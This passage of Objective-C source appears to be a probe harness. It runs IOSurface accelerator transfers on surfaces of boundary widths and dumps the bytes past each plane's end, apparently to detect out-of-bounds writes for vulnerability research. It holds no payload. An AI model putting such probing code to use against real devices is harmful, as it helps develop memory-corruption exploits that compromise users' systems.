                        IOSurfaceUnlock(stSurf, 0, NULL);
                    }
                    kern_return_t stKr = (kern_return_t)0xe00002c7;
                    @try {
                        stKr = fTransfer(accel, curSrc, stSurf, NULL, NULL, NULL, NULL);
                    } @catch (NSException *ex) { (void)ex; stKr = (kern_return_t)0xe00002bc; }
                    NSArray<NSString *> *runs = @[];
                    NSMutableString *p0Tail = [NSMutableString string];
                    NSMutableString *p1Tail = [NSMutableString string];
                    if (IOSurfaceLock(stSurf, kIOSurfaceLockReadOnly, NULL) == KERN_SUCCESS) {
                        const uint8_t *wb = (const uint8_t *)IOSurfaceGetBaseAddress(stSurf);
                        if (wb && stSz > 0) {
                            runs = [self modifiedRunsInBuffer:wb length:stSz];
                            size_t p0End = stCases[ci].p0Off + stCases[ci].p0Sz;
                            for (size_t ti = p0End; ti < p0End + 16 && ti < stSz; ti++) [p0Tail appendFormat:@"%02x", wb[ti]];
                            size_t p1End = stCases[ci].p1Off + stCases[ci].p1Sz;
                            for (size_t ti = p1End; ti < p1End + 16 && ti < stSz; ti++) [p1Tail appendFormat:@"%02x", wb[ti]];
                        }
                        IOSurfaceUnlock(stSurf, kIOSurfaceLockReadOnly, NULL);
                    }
                    NSString *stLine = [NSString stringWithFormat:@"  iosa:%s srcBpr=%zu sz=%zu pl=%zu kr=0x%x runs=[%@] p0Tail=%@ p1Tail=%@",
                                        stCases[ci].tag, srcBpr, stSz, stPl, (unsigned)stKr,
                                        [runs componentsJoinedByString:@","], p0Tail, p1Tail];
                    [KPLog.shared append:stLine];
                    [report appendFormat:@"%@\n", stLine];
                    CFRelease(stSurf);
                } else {
                    NSString *nilLine = [NSString stringWithFormat:@"  iosa:%s -> nil", stCases[ci].tag];
                    [KPLog.shared append:nilLine];
                    [report appendFormat:@"%@\n", nilLine];
                }
            }
            if (src16384x16) CFRelease(src16384x16);
            if (src16385x16) CFRelease(src16385x16);
            if (src32767x16) CFRelease(src32767x16);
            if (src49152x16) CFRelease(src49152x16);
        }
    }

    if (liveSurf) CFRelease(liveSurf);
    if (accel) CFRelease(accel);
    [KPLog.shared clearBreadcrumb];

    [report appendString:@"\nVERDICT: REBOOT_ISO_STEP_COMPLETE\n"];
    return report;
}

@end
